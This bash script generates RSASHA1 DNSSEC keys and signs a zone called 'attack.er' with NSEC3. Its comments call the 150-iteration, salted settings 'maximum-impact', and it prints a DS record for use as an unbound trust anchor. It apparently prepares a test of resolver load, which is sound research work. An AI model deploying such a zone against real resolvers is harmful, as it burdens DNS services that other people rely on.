#!/bin/bash
# sign_zone.sh â€” Generates DNSSEC keys and signs the
# attack zone with maximum-impact NSEC3 parameters.

set -e

ZONE="attack.er"
ZONEFILE="/etc/nsd/attack.er.zone"
SIGNED="/etc/nsd/attack.er.zone.signed"
KEYDIR="/etc/nsd"

cd "$KEYDIR"

# Idempotency: only generate keys if they don't exist
if ls K${ZONE}.+005+*.key >/dev/null 2>&1; then
    echo "[*] Keys already exist, skipping generation."
else
    # Clean up any previous different alg keys
    rm -f K${ZONE}.+*
    
    echo "[*] Generating 2048-bit ZSK using RSASHA1 (alg 5)..."
    ldns-keygen -a RSASHA1 -b 2048 -r /dev/urandom "$ZONE"

    echo "[*] Generating 2048-bit KSK using RSASHA1 (alg 5)..."
    ldns-keygen -a RSASHA1 -b 2048 -r /dev/urandom -k "$ZONE"
fi

echo "[*] Key files found:"
ls -1 K${ZONE}.+005+*.key K${ZONE}.+005+*.private

# Separate KSK and ZSK key file basenames.
KSK_FILE=$(grep -l "257 3" K${ZONE}.+005+*.key | head -1 | sed 's/\.key//')
ZSK_FILE=$(grep -l "256 3" K${ZONE}.+005+*.key | head -1 | sed 's/\.key//')

echo "[*] KSK: ${KSK_FILE}"
echo "[*] ZSK: ${ZSK_FILE}"

# Append public DNSKEY records to a temporary zone file for signing.
TMP_ZONEFILE="/tmp/attack.er.zone.signing"
cp "${ZONEFILE}" "${TMP_ZONEFILE}"
cat "${KSK_FILE}.key" >>"${TMP_ZONEFILE}"
cat "${ZSK_FILE}.key" >>"${TMP_ZONEFILE}"

echo "[*] DNSKEY records appended to temporary zone file."

# Generate a 16-byte (32 hex characters) salt.
SALT=$(openssl rand -hex 16)
echo "[*] Salt generated (16 bytes): ${SALT}"

echo ""
echo "[*] Signing zone with NSEC3..."
rm -f "${SIGNED}"
echo "    Algorithm  : RSASHA1 (alg 5)"
echo "    Iterations : 150"
echo "    Salt       : 16 bytes"
echo "    NSEC3 mode : enabled (-n)"
echo "    Opt-out    : disabled"
echo ""

# ldns-signzone flags used:
#   -n          enable NSEC3
#   -a 1        use SHA-1 hashing algorithm
#   -t 150      150 additional hash iterations
#   -s SALT     hex salt string
#   -o ZONE     zone origin
#   -f OUTPUT   output file
ldns-signzone \
    -n \
    -a 1 \
    -t 150 \
    -s "${SALT}" \
    -o "${ZONE}" \
    -f "${SIGNED}" \
    "${TMP_ZONEFILE}" \
    "${KSK_FILE}" \
    "${ZSK_FILE}"

echo "[*] Signed zone written to: ${SIGNED}"
echo ""

# Verify the signed zone looks correct
echo "[*] NSEC3PARAM record in signed zone:"
grep "NSEC3PARAM" "${SIGNED}" || echo "    WARNING: No NSEC3PARAM found!"

echo ""
echo "[*] First NSEC3 record (confirming iterations):"
grep "NSEC3 " "${SIGNED}" | head -1

echo ""
echo "======================================================="
echo "[*] DS record â€” paste this into unbound.conf as:"
echo "    trust-anchor: \"<output below>\""
echo "======================================================="
ldns-key2ds -n -2 "${KSK_FILE}.key"
echo "======================================================="
echo ""
echo "[*] Zone signing complete."
